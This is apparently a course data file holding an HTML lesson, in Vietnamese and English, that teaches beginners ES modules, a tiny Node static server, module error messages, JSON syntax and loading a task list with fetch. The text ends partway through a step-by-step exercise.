<li>Ảnh và phông gây hầu hết vấn đề: đúng cỡ/định dạng, có width và height, chỉ lazy phần dưới màn hình, fetchpriority cho ảnh chính, WOFF2 với swap và bộ chữ có tiếng Việt.</li>
</ul>

<h3>📚 Tài liệu đầy đủ</h3>
<a class="link-card" href="https://developers.google.com/search/docs/fundamentals/seo-starter-guide" target="_blank" rel="noopener">
  <span class="lc-ico">🔎</span>
  <span class="lc-body"><span class="lc-title">Google Search Central — SEO Starter Guide</span><span class="lc-sub">Hướng dẫn chính thức của Google về tiêu đề, đoạn trích, URL và liên kết, viết dễ hiểu.</span></span>
</a>
<a class="link-card" href="https://web.dev/articles/vitals" target="_blank" rel="noopener">
  <span class="lc-ico">⚡</span>
  <span class="lc-body"><span class="lc-title">web.dev — Web Vitals</span><span class="lc-sub">Định nghĩa và ngưỡng chính thức của LCP, INP và CLS.</span></span>
</a>
<a class="link-card" href="https://ogp.me/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">The Open Graph protocol</span><span class="lc-sub">Đặc tả gốc của các thẻ og: kèm ví dụ.</span></span>
</a>
<a class="link-card" href="https://www.sitemaps.org/protocol.html" target="_blank" rel="noopener">
  <span class="lc-ico">🗺</span>
  <span class="lc-body"><span class="lc-title">sitemaps.org — Protocol</span><span class="lc-sub">Định dạng, giới hạn và quy tắc thoát ký tự của sitemap.xml.</span></span>
</a>
<a class="link-card" href="https://developer.chrome.com/docs/lighthouse/overview" target="_blank" rel="noopener">
  <span class="lc-ico">🚦</span>
  <span class="lc-body"><span class="lc-title">Chrome for Developers — Lighthouse overview</span><span class="lc-sub">Lighthouse đo gì và cách chạy trong DevTools hoặc CI.</span></span>
</a>
<a class="link-card" href="https://datatracker.ietf.org/doc/html/rfc9309" target="_blank" rel="noopener">
  <span class="lc-ico">📑</span>
  <span class="lc-body"><span class="lc-title">RFC 9309 — Robots Exclusion Protocol</span><span class="lc-sub">Chuẩn đứng sau robots.txt: cách khớp và luật dài nhất thắng.</span></span>
</a>
</div>
`,
    },
    {
      title: "A.5 — From WED201c to FER202: ES modules, fetch and thinking in components|||A.5 — Từ WED201c sang FER202: ES module, fetch và tư duy thành phần",
      slug: "wed201c-d7-5-sang-react",
      type: "DOCUMENT",
      isFreePreview: true,
      description: "Học import/export module, fetch JSON hiển thị danh sách đủ bốn trạng thái, vì sao lặp mã DOM dẫn tới component, so sánh DOM thuần với React và lộ trình sang FER202.",
      content: `
<div class="ml-en">
<span class="eyebrow">WED201c · Advanced · Lesson A.5 · From WED201c to FER202</span>
<h2>Split code into modules, fetch data, and group the UI into components: three steps that connect your WED201c pages to React</h2>
<p class="lead">By the end of chapter 3 you can build a page with interactivity in plain JavaScript. This lesson answers a very practical question: <strong>when a page grows, where does that JavaScript start to hurt, and which of those hurts was React created to fix?</strong> When you finish, you can do three things by hand in plain JavaScript, in the browser: (1) split code into several files with <code>import</code>/<code>export</code> (a module is a unit of code that lives in its own file); (2) load a list from a JSON file with <code>fetch</code> and draw it on the page, with all four states: loading, error, empty, has data; (3) look at a piece of DOM code that was copied again and again and say why people gather it into a "component". At the end you can read the same list written in React and point out which line matches which line.</p>

<h3>Where this lesson sits in the course (and why it is worth it)</h3>
<p><strong>This part matches MOOC 3 – Interactivity with JavaScript (Coursera: <em>Interactivity with JavaScript</em>), Modules 3–4 (Arrays &amp; looping, Validating form data), session 7</strong> for the foundations: building a list from an array of data, handling events, avoiding code injection. But <strong>modules, fetch and React are OUTSIDE the WED201c syllabus</strong>: the FLM outline does not contain them, so the TE/PE are unlikely to ask about them directly. This is a <strong>beyond-the-syllabus</strong> lesson for people who want to step on to <strong>FER202</strong> (Front-End Web Development with React, taken after WED201c) without being overwhelmed.</p>
<p>Three situations that show why it matters:</p>
<ul>
<li><strong>The SWP391 team project.</strong> Four people write JS. Student A writes <code>dinhDangGia</code> in <code>trang-chu.js</code>, B copies it to <code>gio-hang.js</code>, C copies it again to <code>admin.js</code>. Next week the lecturer wants "150000" shown as "150.000đ": three places to edit, and one of them will surely be forgotten. A module lets that function live in <strong>one file</strong> that all three places import.</li>
<li><strong>OJT at a company.</strong> The ticket says: "The order list page must get its data from the API, no hard-coding." You will write <code>fetch</code>, handle errors, and in code review someone will ask "why <code>innerHTML</code>?". The two halves of this lesson are exactly that skill set.</li>
<li><strong>A real site, cuongthai.com.</strong> Its interface runs on Next.js (a framework built on React); every course card and every lesson row is a <strong>component</strong> reused in many places. You will see that way of thinking grow out of the pain of "copying code" in section 3.</li>
</ul>
<div class="callout ok">Already learned, not repeated here: building a list from an array and <code>textContent</code> vs <code>innerHTML</code> (<a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d3-7-dom-api">lesson 3.7</a>), <code>map</code>/<code>filter</code> and arrays of objects (<a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d3-6-ham-mang-vong-lap">lesson 3.6</a>), events (<a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d3-8-su-kien">lesson 3.8</a>). To study each half in more depth, the foundations are in the web-foundations course — <a href="/courses/web-foundations/learn?lessonSlug=wf-5-4-fetch-apis">lesson 5.4 fetch</a> and <a href="/courses/web-foundations/learn?lessonSlug=wf-5-5-es-modules">lesson 5.5 ES modules</a> (deeper there, including Node); this lesson follows the WED201c thread: browser, DOM, and the bridge to React.</div>

<h3>The big picture: from a static page to an "application"</h3>
<p>Look back at the road you walked and the road ahead. Each step exists because the previous one <strong>hurt in one specific place</strong>:</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">HTML + CSS</span><span class="lz-d">A static page. To change content you edit every tag by hand.</span></div>
<div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">JavaScript + DOM</span><span class="lz-d">The page reacts and builds lists from arrays (chapter 3). The pain: code grows and sits in one file.</span></div>
<div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Modules (section 1)</span><span class="lz-d">Split code into files, one job per file, importing each other.</span></div>
<div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">fetch (section 2)</span><span class="lz-d">Data is no longer hard-coded; it comes from elsewhere (a JSON file, an API).</span></div>
<div class="lz-step"><span class="lz-k">Step 5</span><span class="lz-t">Components (sections 3–4)</span><span class="lz-d">Repeated UI is gathered into a reusable function/block. React turns this into the official rules of the game.</span></div>
</div>
<p>And here is the layer stack of a modern web page. The key thing to remember: <strong>React does not replace JavaScript</strong>, it stands <em>on top of</em> what you learn in this course:</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">React (FER202)</span><span class="lz-v">Components, state, the UI updates itself when data changes</span></div>
<div class="lz-layer"><span class="lz-k">Build tool (for example Vite)</span><span class="lz-v">Bundles many files and compiles JSX into JavaScript the browser understands</span></div>
<div class="lz-layer"><span class="lz-k">ES modules + fetch + JSON</span><span class="lz-v">Built-in browser standards: split files, load data (this lesson)</span></div>
<div class="lz-layer"><span class="lz-k">DOM API + events</span><span class="lz-v">Chapter 3 of this course</span></div>
<div class="lz-layer"><span class="lz-k">HTML + CSS</span><span class="lz-v">Chapters 1–2 and 4 of this course</span></div>
</div>
<p>One study rule for the whole lesson: <strong>every section has code you type yourself, that runs, and a place that tells you what to open in DevTools</strong>. Do not just read. What appears in the browser window is described in words; every "result" in a grey box is <strong>real output</strong> that was run on the author's machine (Node 26 and Chrome), not imagined.</p>

<h3>Step 0 — Start a small server (modules and fetch do not work when you double-click a file)</h3>
<p>Since the start of the course you double-click an <code>.html</code> file and the browser opens it. The address then begins with <code>file://</code>. That is fine for ordinary pages, but <strong>for modules and fetch the browser blocks it</strong> (a safety reason: a page opened from your disk must not freely read your other files). So you need an <code>http://</code> address. Two ways, pick one:</p>
<ul>
<li><strong>Way A (recommended):</strong> install the <strong>Live Server</strong> extension in VS Code (mentioned in <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d1-5-web-chay-the-nao">lesson 1.5</a>), right-click the <code>.html</code> file → "Open with Live Server".</li>
<li><strong>Way B:</strong> Node.js is installed on your machine (type <code>node -v</code> in a terminal; a version number means yes). Save the file below as <code>serve.mjs</code> next to the pages and run <code>node serve.mjs</code>. No packages to install. You do <em>not</em> need to understand all of it; it is only a server that sends files by path. <strong>If you do not have Node, just use Way A (Live Server)</strong>; everything in this lesson still works and nothing more needs installing.</li>
</ul>
<pre><code class="language-javascript"><span class="tok-comment">// a tiny static server, NO package to install</span>
<span class="tok-comment">// Run with: node serve.mjs</span>
<span class="tok-comment">// default port is 18701; to change it: node serve.mjs 18702</span>
import http from "node:http";
import fs from "node:fs";
import path from "node:path";
import { fileURLToPath, pathToFileURL } from "node:url";

const GOC = path.dirname(fileURLToPath(import.meta.url)); <span class="tok-comment">// folder that holds serve.mjs</span>
const KIEU = {
  ".html": "text/html; charset=utf-8",
  ".js": "text/javascript; charset=utf-8",   <span class="tok-comment">// modules MUST get a JavaScript type</span>
  ".mjs": "text/javascript; charset=utf-8",
  ".json": "application/json; charset=utf-8",
  ".css": "text/css; charset=utf-8",
  ".txt": "text/plain; charset=utf-8",
  ".jsx": "text/plain; charset=utf-8",
};

export function batDau(cong, { im = false } = {}) {
  const may = http.createServer((req, res) =&gt; {
    const duong = decodeURIComponent(new URL(req.url, "http://localhost").pathname);
    const tep = path.normalize(path.join(GOC, duong === "/" ? "/index.html" : duong));
    const hopLe = tep.startsWith(GOC + path.sep) &amp;&amp; fs.existsSync(tep) &amp;&amp; fs.statSync(tep).isFile();
    if (!im) console.log(&#96;&#36;{req.method} &#36;{duong} -&gt; &#36;{hopLe ? 200 : 404}&#96;);
    if (!hopLe) { res.writeHead(404, { "Content-Type": "text/plain; charset=utf-8" }); res.end("Không có tệp này"); return; }
    res.writeHead(200, { "Content-Type": KIEU[path.extname(tep)] ?? "application/octet-stream" });
    fs.createReadStream(tep).pipe(res);
  });
  return new Promise((xong) =&gt; may.listen(cong, "127.0.0.1", () =&gt; xong(may)));
}

if (import.meta.url === pathToFileURL(process.argv[1]).href) {
  const cong = Number(process.argv[2] ?? 18701);
  await batDau(cong);
  console.log(&#96;Mở trình duyệt: http://127.0.0.1:&#36;{cong}/  (Ctrl+C để dừng)&#96;);
}</code></pre>
<p>Once it runs, every time the browser asks for a file the terminal prints one log line. Below is the real log when I request four paths (three exist, one does not), together with the <strong>content type</strong> (Content-Type) the server sends back. Notice that a <code>.js</code> file must be sent with a JavaScript type, otherwise the browser refuses to run it as a module.</p>
<div class="out">GET /01-module.html -&gt; 200
   → 200 text/html; charset=utf-8
GET /01-main.js -&gt; 200
   → 200 text/javascript; charset=utf-8
GET /01-dinh-dang.js -&gt; 200
   → 200 text/javascript; charset=utf-8
GET /khong-co.js -&gt; 404
   → 404 text/plain; charset=utf-8</div>
<div class="pitfall co-tieu-de"><p><strong>Trap — opening a module page by double-click (file://) and then thinking "the code is wrong".</strong> The page does nothing, the console is red with a CORS error, and you hunt for a bug in code that is correct. Rule: whenever you see <code>module</code>, <code>import</code> or <code>fetch</code>, <strong>always open through http://</strong> (Live Server or <code>node serve.mjs</code>). In this lesson every page is opened with an address like <code>http://127.0.0.1:18701/01-module.html</code>.</p></div>

<h3>1. ES modules: split code into files with import/export</h3>
<h4>The problem with ordinary script tags</h4>
<p>With <code>&lt;script src="a.js"&gt;</code> and then <code>&lt;script src="b.js"&gt;</code>, the two files <strong>share one global scope</strong>. Picture a whole team writing on <strong>one whiteboard</strong>: everyone sees everything, so two people using the same variable name overwrite each other, and the order in which files are included matters (a file that uses a function must come after the file that defines it). A <strong>module</strong> is like each person having their <strong>own desk drawer</strong>: whatever is in the drawer is yours alone, and only what you deliberately <strong>export</strong> can be <strong>imported</strong> by others.</p>
<h4>Syntax: export and import</h4>
<table>
<thead><tr><th>What you want</th><th>In the exporting file</th><th>In the importing file</th></tr></thead>
<tbody>
<tr><td><strong>Named</strong> export (many allowed)</td><td><code>export function dinhDangGia() {}</code> or <code>export const TEN_SITE = "…"</code></td><td><code>import { dinhDangGia, TEN_SITE } from "./01-dinh-dang.js"</code> — curly braces, <strong>the name must match</strong></td></tr>
<tr><td><strong>Default</strong> export (at most one per file)</td><td><code>export default function chao() {}</code></td><td><code>import chao from "./01-dinh-dang.js"</code> — no braces, <strong>you choose the name</strong></td></tr>
<tr><td>Rename while importing</td><td>—</td><td><code>import { TEN_SITE as tenSite } from "…"</code></td></tr>
<tr><td>Import everything into one "namespace"</td><td>—</td><td><code>import * as dd from "./01-dinh-dang.js"</code> then call <code>dd.dinhDangGia(…)</code></td></tr>
</tbody>
</table>
<h4>Try it step by step — your first module</h4>
<p>Create a folder <code>a5-demo</code> with the three files below (type them, do not copy-paste, so your hands remember). The first file is the module that gets imported:</p>
<pre><code class="language-javascript"><span class="tok-comment">// ONE module: it has its own scope</span>
const donVi = "đ"; <span class="tok-comment">// does not leak onto window</span>

export function dinhDangGia(so) { <span class="tok-comment">// named export</span>
  return so.toLocaleString("vi-VN") + donVi;
}

export const TEN_SITE = "Nhóm SWP391";

export default function chao(ten) { <span class="tok-comment">// default export (at most one per module)</span>
  return &#96;Xin chào &#36;{ten}, đây là &#36;{TEN_SITE}&#96;;
}</code></pre>
<p>The second file imports from the first, logs to the console and writes text into the page:</p>
<pre><code class="language-javascript"><span class="tok-comment">// the main module, importing from the other one</span>
import chao, { dinhDangGia, TEN_SITE as tenSite } from "./01-dinh-dang.js"; <span class="tok-comment">// remember "./" and the .js extension</span>

console.log(chao("Cường"));
console.log(dinhDangGia(150000));
console.log("tenSite:", tenSite);
console.log("typeof donVi:", typeof donVi);              <span class="tok-comment">// donVi is private to the other module</span>
console.log("this ở cấp cao nhất:", this);               <span class="tok-comment">// in a module: undefined</span>

document.getElementById("kq").textContent = chao("Cường") + " — " + dinhDangGia(150000);
document.getElementById("nut-ok").addEventListener("click", () =&gt; {
  document.getElementById("kq").textContent = "Bấm xong: " + dinhDangGia(99000);
});</code></pre>
<p>The third file is the HTML page. The only thing different from an ordinary script tag is <code>type="module"</code>. (I added <code>00-chung.css</code> only to make the page prettier; you can drop the <code>link</code> line.)</p>
<pre><code class="language-html">&lt;!DOCTYPE html&gt;
&lt;html lang="vi"&gt;
&lt;head&gt;
  &lt;meta charset="utf-8"&gt;
  &lt;title&gt;A.5 — 01 module&lt;/title&gt;
  &lt;link rel="stylesheet" href="00-chung.css"&gt;
&lt;/head&gt;
&lt;body&gt;
  &lt;h1&gt;01 — import/export&lt;/h1&gt;
  &lt;p id="kq"&gt;(chưa chạy)&lt;/p&gt;
  &lt;button id="nut-ok"&gt;Cách đúng: addEventListener trong module&lt;/button&gt;
  &lt;button id="nut-loi" onclick="chao('Cường')"&gt;Cách sai: onclick trong HTML&lt;/button&gt;

  <span class="tok-comment">&lt;!-- type="module" is what differs from a classic script --&gt;</span>
  &lt;script type="module" src="01-main.js"&gt;&lt;/script&gt;
&lt;/body&gt;
&lt;/html&gt;</code></pre>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Open the page over http</span><span class="lz-d">Live Server or <code>node serve.mjs</code>, then go to <code>/01-module.html</code>. The page shows the greeting with "150.000đ".</span></div>
<div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Open DevTools → Console</span><span class="lz-d">F12 (Windows) or Cmd+Option+I (Mac). You see five log lines; <code>typeof donVi</code> is <code>undefined</code>: the other module's private variable does not leak out.</span></div>
<div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">DevTools → Network → reload</span><span class="lz-d">You see <strong>two</strong> <code>.js</code> files downloaded: <code>01-main.js</code> first, then <code>01-dinh-dang.js</code> pulled in by <code>import</code>. The Initiator column of the second one usually points back to <code>01-main.js</code> (the display can differ slightly between Chrome versions).</span></div>
<div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Click both buttons</span><span class="lz-d">The "right way" button changes the text on the page. The "wrong way" button (using <code>onclick</code> in the HTML) turns the console red: see the trap below.</span></div>
</div>
<p>Below is what real Chrome recorded when I opened this page (I used headless Chrome driven by code, and clicked the buttons by code). The line <code>Failed to load resource … 404</code> is <strong>not your bug</strong>: it is the browser asking for the tab icon <code>/favicon.ico</code>, which the page does not have.</p>
<div class="out">=== 01-module.html (qua http) ===
console&gt; Xin chào Cường, đây là Nhóm SWP391
console&gt; 150.000đ
console&gt; tenSite: Nhóm SWP391
console&gt; typeof donVi: undefined
console&gt; this ở cấp cao nhất: undefined
console&gt; (trình duyệt) Failed to load resource: the server responded with a status of 404 (Not Found)
console&gt; (lỗi) ReferenceError: chao is not defined
DOM&gt; #kq = Xin chào Cường, đây là Nhóm SWP391 — 150.000đ
DOM&gt; #kq sau khi bấm nút đúng = Bấm xong: 99.000đ
DOM&gt; typeof window.chao = undefined | typeof window.donVi = undefined</div>
<p>Reading the result: <code>this</code> at the top level of a module is <code>undefined</code> (in an ordinary script it is <code>window</code>), and neither <code>window.chao</code> nor <code>window.donVi</code> exists: a module <strong>does not pollute</strong> the global scope. That is the biggest benefit.</p>

<h4>How a module differs from an ordinary script — a memory table</h4>
<table>
<thead><tr><th>Point</th><th>Ordinary script</th><th><code>type="module"</code></th></tr></thead>
<tbody>
<tr><td>Scope</td><td>Shared by the whole page; top-level <code>var</code> and function declarations become properties of <code>window</code></td><td>Per file; nothing leaks onto <code>window</code></td></tr>
<tr><td>Strict mode</td><td>You must turn it on with <code>"use strict"</code></td><td>Always on</td></tr>
<tr><td>When it runs</td><td>Runs as soon as the tag is met (blocking page building) unless it has <code>defer</code>/<code>async</code></td><td>By default like <code>defer</code>: downloads in parallel, runs <strong>after the page is parsed</strong>, in order</td></tr>
<tr><td>Top-level <code>this</code></td><td><code>window</code></td><td><code>undefined</code></td></tr>
<tr><td>Top-level <code>await</code></td><td>No</td><td>Yes (as in <code>02-main.js</code> below)</td></tr>
<tr><td>Loading the same file many times</td><td>Runs again each time there is a tag</td><td>Each address is loaded and run <strong>once</strong>, however many files import it</td></tr>
<tr><td>Needs http(s)?</td><td>No</td><td>Yes (the browser loads it with an origin-checked mechanism)</td></tr>
</tbody>
</table>
<p>About "runs after the page is parsed": because of that, code in a module <strong>does not need</strong> to wait for <code>DOMContentLoaded</code> (learned in <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d3-8-su-kien">lesson 3.8</a>) to find elements; a <code>&lt;p id="kq"&gt;</code> is found whether it sits above or below the script tag.</p>

<h4>Facts about modules, run for real</h4>
<p>The module rules are defined by the ECMAScript standard, so browsers and Node follow the same ones. To see them quickly without opening a page, I run them in Node. Two files: <code>06-dem.mjs</code> is imported, <code>06-chay.mjs</code> does the importing. (The <code>.mjs</code> extension is how you tell Node "this is an ES module"; in the browser you do not need it.)</p>
<pre><code class="language-javascript"><span class="tok-comment">// the module that gets imported</span>
console.log("  [06-dem] đang chạy lần đầu (và duy nhất)");
export let dem = 0;
export function tang() { dem += 1; }
export default "giá trị mặc định";</code></pre>
<pre><code class="language-javascript"><span class="tok-comment">// a few facts about ES modules (same rules in browsers and Node)</span>
console.log("(1) dòng đầu tiên của 06-chay.mjs");
import macDinh, { dem, tang } from "./06-dem.mjs"; <span class="tok-comment">// imports are hoisted: they run first</span>

console.log("(2) mặc định:", macDinh);
console.log("(3) dem trước khi tang():", dem);
tang();
console.log("(4) dem sau khi tang():", dem, "&lt;- liên kết sống, không phải bản sao"); <span class="tok-comment">// live binding, not a copy</span>

try { dem = 99; } catch (loi) { console.log("(5) gán cho import:", loi.name + ": " + loi.message); }

await import("./06-dem.mjs"); <span class="tok-comment">// import again: does NOT run again</span>
console.log("(6) nhập lần hai xong, vẫn chỉ có đúng một dòng [06-dem] ở trên");

console.log("(7) this ở cấp cao nhất:", this);
try { chuaKhaiBao = 5; } catch (loi) { console.log("(8) strict mode mặc định:", loi.name + ": " + loi.message); }

import * as tatCa from "./06-dem.mjs"; <span class="tok-comment">// import the whole namespace</span>
console.log("(9) các tên export:", Object.keys(tatCa).join(", "));</code></pre>
<div class="out">  [06-dem] đang chạy lần đầu (và duy nhất)
(1) dòng đầu tiên của 06-chay.mjs
(2) mặc định: giá trị mặc định
(3) dem trước khi tang(): 0
(4) dem sau khi tang(): 1 &lt;- liên kết sống, không phải bản sao
(5) gán cho import: TypeError: Assignment to constant variable.
(6) nhập lần hai xong, vẫn chỉ có đúng một dòng [06-dem] ở trên
(7) this ở cấp cao nhất: undefined
(8) strict mode mặc định: ReferenceError: chuaKhaiBao is not defined
(9) các tên export: default, dem, tang</div>
<p>Reading line by line, here are four things worth remembering:</p>
<ul>
<li><strong>Imports are hoisted and run first.</strong> The <code>[06-dem]</code> line appears <em>before</em> line "(1)", even though the <code>import</code> sits after <code>console.log("(1)…")</code> in the file. Do not put <code>import</code> in the middle of a file and expect it to run "in reading order".</li>
<li><strong>Live bindings.</strong> From (3) to (4), <code>dem</code> goes from 0 to 1 when the other file calls <code>tang()</code>. An imported name is <strong>not a copy</strong>; it is a "window" onto the original variable.</li>
<li><strong>But the importer may not assign to it.</strong> Line (5): <code>TypeError: Assignment to constant variable.</code> To change it, ask the exporting file to offer a function (like <code>tang()</code>).</li>
<li><strong>Importing many times runs once.</strong> Line (6): two imports but only one <code>[06-dem]</code> line. That is why a module is a good place to keep "one shared instance" (a connection, a configuration).</li>
</ul>

<h4>Three module errors you will meet in your first week</h4>
<p>I made three deliberate mistakes and let real Chrome report them. Remember the face of each message so next time you can read it and know what to fix.</p>
<p><strong>Error 1 — forgetting <code>type="module"</code></strong> (the page <code>01-thieu-type.html</code> uses an ordinary <code>&lt;script src="01-main.js"&gt;</code> for a file that contains <code>import</code>):</p>
<div class="out">=== 01-thieu-type.html (quên type=module) ===
console&gt; (lỗi) SyntaxError: Cannot use import statement outside a module
DOM&gt; #kq = (chưa chạy)</div>
<p><strong>Error 2 — a missing <code>./</code> at the start of the path</strong> (<code>import … from "01-dinh-dang.js"</code>):</p>
<div class="out">=== 01-sai-duong-dan.html (thiếu ./) ===
console&gt; (lỗi) TypeError: Failed to resolve module specifier "01-dinh-dang.js". Relative references must start with either "/", "./", or "../".
DOM&gt; #kq = (chưa chạy)</div>
<p><strong>Error 3 — opening through <code>file://</code></strong> (the same <code>01-module.html</code> but double-clicked). I replaced the path on my machine with "…" in the message:</p>
<div class="out">=== 01-module.html (mở bằng file://) ===
console&gt; (trình duyệt) Access to script at 'file://…/01-main.js' from origin 'null' has been blocked by CORS policy: Cross origin requests are only supported for protocol schemes: chrome, chrome-experimental-site-token-provider, chrome-extension, chrome-untrusted, data, http, https, isolated-app.
console&gt; (trình duyệt) Failed to load resource: net::ERR_FAILED
DOM&gt; #kq = (chưa chạy)</div>
<table>
<thead><tr><th>Message (shortened)</th><th>Cause</th><th>Fix</th></tr></thead>
<tbody>
<tr><td><code>Cannot use import statement outside a module</code></td><td>The file has <code>import</code>/<code>export</code> but the script tag is an ordinary script</td><td>Add <code>type="module"</code></td></tr>
<tr><td><code>Failed to resolve module specifier … must start with "/", "./", or "../"</code></td><td>The import path was written bare, like a package name</td><td>Write <code>./file-name.js</code> (the browser <strong>does not add</strong> <code>./</code> and does not add the <code>.js</code> extension for you)</td></tr>
<tr><td><code>blocked by CORS policy … from origin 'null'</code></td><td>Opened via <code>file://</code></td><td>Open via <code>http://</code> (Live Server / <code>node serve.mjs</code>)</td></tr>
<tr><td><code>X is not defined</code> when clicking a button with <code>onclick="X()"</code></td><td>The function lives in module scope, while an <code>onclick</code> attribute in HTML only sees the global scope</td><td>Attach it with <code>addEventListener</code> inside the module</td></tr>
</tbody>
</table>
<div class="pitfall co-tieu-de"><p><strong>Trap — calling a module function from <code>onclick="…"</code> in the HTML.</strong> It works with ordinary scripts so many old tutorials teach it, but with modules it reports <code>ReferenceError: chao is not defined</code> (you just saw it in the output above). The right way is to select the element inside the module and use <code>addEventListener</code> as in <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d3-8-su-kien">lesson 3.8</a>.</p></div>
<div class="pitfall co-tieu-de"><p><strong>Trap — mixing up default and named exports.</strong> <code>export default function chao() {}</code> is imported with <code>import chao from …</code> (no braces). <code>export function dinhDangGia() {}</code> is imported with <code>import { dinhDangGia } from …</code> (with braces). Wrong braces do <strong>not</strong> give <code>undefined</code>; one of two things happens instead. (1) The file has only a default export and you write <code>import { chao } from …</code>: the browser fails at once with <code>SyntaxError: … does not provide an export named 'chao'</code>. (2) You write <code>import dinhDangGia from …</code> (no braces), which takes the file's <em>default export</em>, so you get a <em>different function</em> under the name you chose and calling it runs the wrong code (for example <code>chao</code> instead of the price formatter). If that file has no default export at all, that is a <code>SyntaxError</code> too. Tip: most teams at companies prefer named exports, because a misspelled name fails immediately, while with a default export anyone can call it anything.</p></div>

<h3>2. fetch: load JSON from somewhere else and draw it as a list</h3>
<h4>What JSON is (and why the punctuation goes wrong so often)</h4>
<p><strong>JSON</strong> (JavaScript Object Notation) is a <strong>text format</strong> for sending data from machine to machine. It looks like a JavaScript object but is <strong>stricter</strong>. This table is what you must memorise:</p>
<table>
<thead><tr><th>Rule</th><th>JavaScript object (allowed)</th><th>JSON (required)</th></tr></thead>
<tbody>
<tr><td>Key (property name)</td><td><code>{ ten: "An" }</code></td><td><code>{ "ten": "An" }</code> — always in <strong>double quotes</strong></td></tr>
<tr><td>String</td><td><code>'An'</code> or <code>"An"</code></td><td>Only <code>"An"</code> (double quotes)</td></tr>
<tr><td>Trailing comma</td><td>Allowed</td><td><strong>Forbidden</strong></td></tr>
<tr><td>Comments (<code>//</code>)</td><td>Allowed</td><td><strong>Forbidden</strong></td></tr>
<tr><td>Functions, <code>undefined</code></td><td>Allowed</td><td>Do not exist</td></tr>
</tbody>
</table>
<p>Our data file, <code>02-viec.json</code> — the task list of a project team (the names are made up for fun):</p>
<pre><code class="language-json">[
  { "id": 1, "tieuDe": "Vẽ wireframe trang chủ", "nguoiLam": "Minh", "xong": true },
  { "id": 2, "tieuDe": "Dựng HTML trang đăng ký", "nguoiLam": "Lan", "xong": true },
  { "id": 3, "tieuDe": "Viết CSS responsive", "nguoiLam": "Cường", "xong": false },
  { "id": 4, "tieuDe": "Kiểm form bằng JavaScript", "nguoiLam": "Hùng", "xong": false },
  { "id": 5, "tieuDe": "Đưa lên GitHub Pages", "nguoiLam": "Lan", "xong": false }
]</code></pre>
<h4>fetch: ask the server, get a claim ticket</h4>
<p><code>fetch(url)</code> sends a <strong>request</strong> to that address and returns a <strong>Promise</strong> ("the result will arrive later"). Picture buying bubble tea: the counter hands you <strong>ticket number 27</strong> immediately, the cup comes later. The ticket is the Promise; <code>await</code> means "stand and wait until my number is called". Because <code>fetch</code> must wait for the network, everything you do with the result comes after <code>await</code> (more in <a href="/courses/web-foundations/learn?lessonSlug=wf-5-3-async-await">web-foundations lesson 5.3</a>).</p>
<p>There are <strong>two layers</strong> of waiting, and that is where newcomers mix things up: <code>await fetch(url)</code> gives a <code>Response</code> once the server has <em>started</em> answering (it has a status code and headers); <code>await res.json()</code> reads the rest of the body and <strong>parses the JSON</strong>. This is the code of the page <code>02-fetch.html</code>:</p>
<pre><code class="language-javascript"><span class="tok-comment">// fetch JSON, then draw it as a list</span>
const ul = document.getElementById("ds");
const trangThai = document.getElementById("trang-thai");

async function taiViec(url) {
  const res = await fetch(url);
  if (!res.ok) throw new Error("HTTP " + res.status); <span class="tok-comment">// 404/500 do NOT throw by themselves</span>
  return res.json();                                   <span class="tok-comment">// returns a Promise</span>
}

function ve(dsViec) {
  ul.replaceChildren(); <span class="tok-comment">// clear, then redraw</span>
  for (const v of dsViec) {
    const li = document.createElement("li");
    li.textContent = (v.xong ? "✅ " : "⬜ ") + v.tieuDe + " — " + v.nguoiLam; <span class="tok-comment">// textContent: safe</span>
    ul.append(li);
  }
}

const url = new URLSearchParams(location.search).get("ds") ?? "02-viec.json";
trangThai.textContent = "Đang tải…";
try {
  const dsViec = await taiViec(url); <span class="tok-comment">// top-level await: only modules have it</span>
  ve(dsViec);
  trangThai.textContent = dsViec.length === 0 ? "Chưa có việc nào." : &#96;Đã tải &#36;{dsViec.length} việc.&#96;;
} catch (loi) {
  trangThai.textContent = "Không tải được: " + loi.message;
}</code></pre>
<pre><code class="language-html">&lt;!DOCTYPE html&gt;
&lt;html lang="vi"&gt;
&lt;head&gt;
  &lt;meta charset="utf-8"&gt;
  &lt;title&gt;A.5 — 02 fetch JSON&lt;/title&gt;
  &lt;link rel="stylesheet" href="00-chung.css"&gt;
&lt;/head&gt;
&lt;body&gt;
  &lt;h1&gt;02 — Việc của nhóm (lấy bằng fetch)&lt;/h1&gt;
  &lt;p id="trang-thai"&gt;…&lt;/p&gt;
  &lt;ul id="ds"&gt;&lt;/ul&gt;
  &lt;script type="module" src="02-main.js"&gt;&lt;/script&gt;
&lt;/body&gt;
&lt;/html&gt;</code></pre>
<p>Worth noticing in the code: (a) <code>if (!res.ok) throw …</code> — the reason is in the trap below; (b) <code>await</code> stands right at the top level of the module, no <code>async</code> function wrapper needed (only modules can do this); (c) it draws with <code>textContent</code> (more in "The attacker's corner"); (d) <code>try…catch</code> collects every kind of error in one place and tells the user.</p>
<h4>Try it step by step — the four states of a list</h4>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Create three files</span><span class="lz-d"><code>02-viec.json</code>, <code>02-main.js</code>, <code>02-fetch.html</code> in the same folder, and open <code>/02-fetch.html</code> over http.</span></div>
<div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Look at DevTools → Network</span><span class="lz-d">Filter "Fetch/XHR": you see the line <code>02-viec.json</code>, status 200, and the Preview tab shows the array expanded. In the Headers tab, <code>Content-Type</code> starts with <code>application/json</code>.</span></div>
